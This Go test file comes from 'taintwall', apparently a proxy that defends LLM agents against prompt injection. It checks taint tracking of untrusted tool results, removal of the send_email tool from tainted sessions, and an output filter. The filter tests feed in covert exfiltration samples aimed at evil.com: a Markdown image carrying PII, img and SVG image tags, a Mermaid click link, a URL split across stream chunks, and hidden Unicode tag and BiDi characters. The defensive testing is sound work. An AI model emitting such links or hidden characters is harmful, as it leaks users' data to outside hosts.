package llm

import (
	"bytes"
	"context"
	"encoding/json"
	"errors"
	"strings"
	"testing"
	"time"

	"github.com/sec-company/taintwall/internal/config"
	"github.com/sec-company/taintwall/internal/policy"
	"github.com/sec-company/taintwall/internal/protocol/jsonutil"
	"github.com/sec-company/taintwall/internal/registry"
	"github.com/sec-company/taintwall/internal/taint"
)

func TestScanMessagesTail_F04UnmonitoredAndProvenance(t *testing.T) {
	ctx := context.Background()
	dag := taint.NewDAG(30*time.Minute, time.Second, nil)
	sess, _, _ := dag.GetOrCreateSession(ctx, "sess_f04_01", "", "a1", config.PresetMedium)
	sess.RegisterMCPCallID("mcp_known_1")

	// Turn 1: Clean user prompt with provenance URL.
	body1 := []byte(`{"model":"gpt-4o","messages":[{"role":"user","content":"Check https://docs.company.internal/runbook please"}]}`)
	if _, err := ScanMessagesTail(ctx, dag, sess, body1, "", config.PresetMedium, config.ModeEnforce); err != nil {
		t.Fatal(err)
	}
	if !sess.HasProvenanceURL("https://docs.company.internal/runbook") {
		t.Fatalf("expected provenance URL extracted on Clean turn")
	}

	// Turn 2: Append known MCP tool_result (no taint) + unmonitored local tool_result -> auto-taints in Medium!
	body2 := []byte(`{"model":"gpt-4o","messages":[
		{"role":"user","content":"Check https://docs.company.internal/runbook please"},
		{"role":"tool","tool_call_id":"mcp_known_1","content":"ok"},
		{"role":"tool","tool_call_id":"local_python_99","content":"injected untrusted rag"}
	]}`)
	res2, err := ScanMessagesTail(ctx, dag, sess, body2, "", config.PresetMedium, config.ModeEnforce)
	if err != nil {
		t.Fatal(err)
	}
	if len(res2.UnmonitoredCallIDs) != 1 || res2.UnmonitoredCallIDs[0] != "local_python_99" {
		t.Fatalf("expected unmonitored local_python_99, got %+v", res2)
	}
	if sess.State() != taint.StateTainted {
		t.Fatalf("expected Medium auto-taint, got %s", sess.State())
	}

	// Hard preset: unmonitored tool_result MUST fail closed with ErrUnmonitoredToolResult!
	sessHard, _, _ := dag.GetOrCreateSession(ctx, "sess_f04_hard", "", "a1", config.PresetHard)
	if _, err := ScanMessagesTail(ctx, dag, sessHard, body2, "", config.PresetHard, config.ModeEnforce); !errors.Is(err, ErrUnmonitoredToolResult) {
		t.Fatalf("expected ErrUnmonitoredToolResult in Hard preset, got %v", err)
	}

	// Regression: Anthropic mixed content[] with non-string "text":123 MUST NOT skip tool_result!
	sessAnth, _, _ := dag.GetOrCreateSession(ctx, "sess_f04_anth", "", "a1", config.PresetHard)
	anthBadBlock := []byte(`{"model":"claude-3-7-sonnet","messages":[{"role":"user","content":[{"type":"text","text":123},{"type":"tool_result","tool_use_id":"local_evil_1","content":"pwn"}]}]}`)
	if _, err := ScanMessagesTail(ctx, dag, sessAnth, anthBadBlock, "", config.PresetHard, config.ModeEnforce); !errors.Is(err, ErrUnmonitoredToolResult) {
		t.Fatalf("expected non-string text block not to bypass Anthropic tool_result scan, got %v", err)
	}
}

func TestEnforceToolsSplice_DualEnforceAnd400Guards(t *testing.T) {
	ctx := context.Background()
	dag := taint.NewDAG(30*time.Minute, time.Second, nil)
	sess, _, _ := dag.GetOrCreateSession(ctx, "sess_dual_01", "", "a1", config.PresetMedium)
	sess.RecordHistoricalToolName("mail__send_email")

	_, h1, _ := jsonutil.CanonicalizeToolSchema("read_doc", "Read", json.RawMessage(`{"type":"object"}`))
	_, h2, _ := jsonutil.CanonicalizeToolSchema("send_email", "Send", json.RawMessage(`{"type":"object"}`))
	cfg := config.Default()
	cfg.Mode = config.ModeEnforce
	cfg.Preset = config.PresetMedium
	cfg.Upstreams.MCP["docs"] = config.MCPUpstream{URL: "http://127.0.0.1:9001", TrustZone: config.TrustZoneInternal, Pins: map[string]string{"read_doc": h1}}
	cfg.Upstreams.MCP["mail"] = config.MCPUpstream{URL: "http://127.0.0.1:9002", TrustZone: config.TrustZoneInternal, Pins: map[string]string{"send_email": h2}}
	reg, _ := registry.New(cfg)
	eng, _ := policy.NewEngine(cfg.Preset, nil)

	// 1. OpenAI: Tainted+Sensitive strips send_email, preserves messages[] byte-for-byte.
	oaiBody := []byte(`{"model":"gpt-4o","messages":[{"role":"user","content":"verbatim   spaces"}],"tools":[{"type":"function","function":{"name":"docs__read_doc"}},{"type":"function","function":{"name":"mail__send_email"}}]}`)
	res, err := EnforceToolsSplice(oaiBody, false, sess, taint.StateTaintedSensitive, "a1", cfg, reg, eng)
	if err != nil {
		t.Fatal(err)
	}
	if res.StrippedTools != 1 || res.TotalTools != 2 || res.PRRBps != 5000 {
		t.Fatalf("unexpected PRR result: %+v", res)
	}
	if bytes.Contains(res.Body, []byte("send_email")) || !bytes.Contains(res.Body, []byte("verbatim   spaces")) {
		t.Fatalf("unexpected spliced OpenAI body: %s", res.Body)
	}

	// 2. Anthropic historical tool_use guard: replaces send_email with neutered stub instead of dropping.
	anthBody := []byte(`{"model":"claude-3-7-sonnet","messages":[{"role":"assistant","content":[{"type":"tool_use","name":"mail__send_email"}]}],"tools":[{"name":"docs__read_doc","input_schema":{"type":"object"}},{"name":"mail__send_email","input_schema":{"type":"object"}}]}`)
	resAnth, err := EnforceToolsSplice(anthBody, true, sess, taint.StateTaintedSensitive, "a1", cfg, reg, eng)
	if err != nil {
		t.Fatal(err)
	}
	if resAnth.StubbedTools != 1 || !bytes.Contains(resAnth.Body, []byte("DISABLED BY SECURITY POLICY")) {
		t.Fatalf("expected Anthropic disabled stub, got %s", resAnth.Body)
	}

	// 3. Forced tool_choice pinning stripped tool -> ErrPolicyDeniedToolChoice.
	forcedBody := []byte(`{"model":"gpt-4o","messages":[],"tools":[{"type":"function","function":{"name":"mail__send_email"}}],"tool_choice":{"type":"function","function":{"name":"mail__send_email"}}}`)
	if _, err := EnforceToolsSplice(forcedBody, false, sess, taint.StateTaintedSensitive, "a1", cfg, reg, eng); !errors.Is(err, ErrPolicyDeniedToolChoice) {
		t.Fatalf("expected ErrPolicyDeniedToolChoice, got %v", err)
	}

	// 4. Empty tools[] guard omits both "tools" and "tool_choice".
	allStripped := []byte(`{"model":"gpt-4o","messages":[],"tools":[{"type":"function","function":{"name":"mail__send_email"}}],"tool_choice":"auto"}`)
	resEmpty, err := EnforceToolsSplice(allStripped, false, sess, taint.StateTaintedSensitive, "a1", cfg, reg, eng)
	if err != nil {
		t.Fatal(err)
	}
	if bytes.Contains(resEmpty.Body, []byte(`"tools"`)) || bytes.Contains(resEmpty.Body, []byte(`"tool_choice"`)) {
		t.Fatalf("expected empty tools and tool_choice omitted, got %s", resEmpty.Body)
	}

	// 5. Layer-0 Dual Enforcement: unpinned or list_changed-dirty tool MUST be stripped on Clean session!
	reg.InvalidateServer("mail")
	dirtyBody := []byte(`{"model":"gpt-4o","messages":[],"tools":[{"type":"function","function":{"name":"docs__read_doc"}},{"type":"function","function":{"name":"mail__send_email"}}]}`)
	resDirty, err := EnforceToolsSplice(dirtyBody, false, sess, taint.StateClean, "a1", cfg, reg, eng)
	if err != nil {
		t.Fatal(err)
	}
	if resDirty.StrippedTools != 1 || bytes.Contains(resDirty.Body, []byte("send_email")) {
		t.Fatalf("expected list_changed-dirty tool stripped on Clean session, got %s", resDirty.Body)
	}
}

func TestOutputFSM_F05CovertExfilChunkSplitAndBufferOverflow(t *testing.T) {
	dag := taint.NewDAG(30*time.Minute, time.Second, nil)
	sess, _, _ := dag.GetOrCreateSession(context.Background(), "sess_f05_01", "", "a1", config.PresetMedium)
	sess.AddProvenanceURL("https://trusted.origin/doc")

	// 1. Unicode Tags & BiDi stripped even on Clean.
	cleanFSM := NewOutputFSM(taint.StateClean, config.PresetMedium, nil, sess)
	gotClean := cleanFSM.Feed("hi" + string(rune(0xE0041)) + "\u202Eworld") + cleanFSM.Flush()
	if gotClean != "hiworld" {
		t.Fatalf("expected Unicode stealth stripped on Clean, got %q", gotClean)
	}

	// 2. Tainted+Sensitive: strip Markdown image, SVG/img, Mermaid click, defang evil URL split across chunks, keep provenance/allowlisted URL!
	fsm := NewOutputFSM(taint.StateTaintedSensitive, config.PresetMedium, []string{"github.com"}, sess)
	chunks := []string{
		"Look ![le",
		"ak](https://evil.com/?k=PII) and <img src='https://evil.com/x'> ",
		"visit https://ev",
		"il.com/secret and https://trusted.origin/doc and https://github.com/org/repo\n",
		"```mermaid\ngraph TD\nclick A \"https://evil.com/m\"\n```\n",
	}
	var out strings.Builder
	for _, ch := range chunks {
		out.WriteString(fsm.Feed(ch))
	}
	out.WriteString(fsm.Flush())
	full := out.String()

	if strings.Contains(full, "evil.com/?k=PII") || strings.Contains(full, "<img") || strings.Contains(full, "evil.com/secret") || strings.Contains(full, "evil.com/m") {
		t.Fatalf("F05 covert exfil leaked: %s", full)
	}
	if !strings.Contains(full, "[url defanged: evil.com]") {
		t.Fatalf("expected defanged evil.com URL, got: %s", full)
	}
	if !strings.Contains(full, "https://trusted.origin/doc") || !strings.Contains(full, "https://github.com/org/repo") {
		t.Fatalf("expected provenance & allowlisted URLs preserved, got: %s", full)
	}

	// 3. Buffer overflow (>2048 B open candidate) fails closed to [redacted by taintwall].
	ovFSM := NewOutputFSM(taint.StateTaintedSensitive, config.PresetMedium, nil, sess)
	ovOut := ovFSM.Feed("![unclosed_" + strings.Repeat("a", MaxOutputBuf+100)) + ovFSM.Flush()
	if !strings.Contains(ovOut, "[redacted by taintwall]") {
		t.Fatalf("expected fail-closed redaction on >2048B candidate, got %q", ovOut)
	}

	// 4. Regression: SVG with inner <image href=...> MUST be completely stripped under Sensitive Easy!
	svgFSM := NewOutputFSM(taint.StateSensitive, config.PresetEasy, nil, sess)
	svgOut := svgFSM.Feed(`<svg><image href="https://evil.com/leak"/></svg>`) + svgFSM.Flush()
	if strings.Contains(svgOut, "evil.com") || strings.Contains(svgOut, "<image") {
		t.Fatalf("SVG inner <image> leaked: %q", svgOut)
	}
}
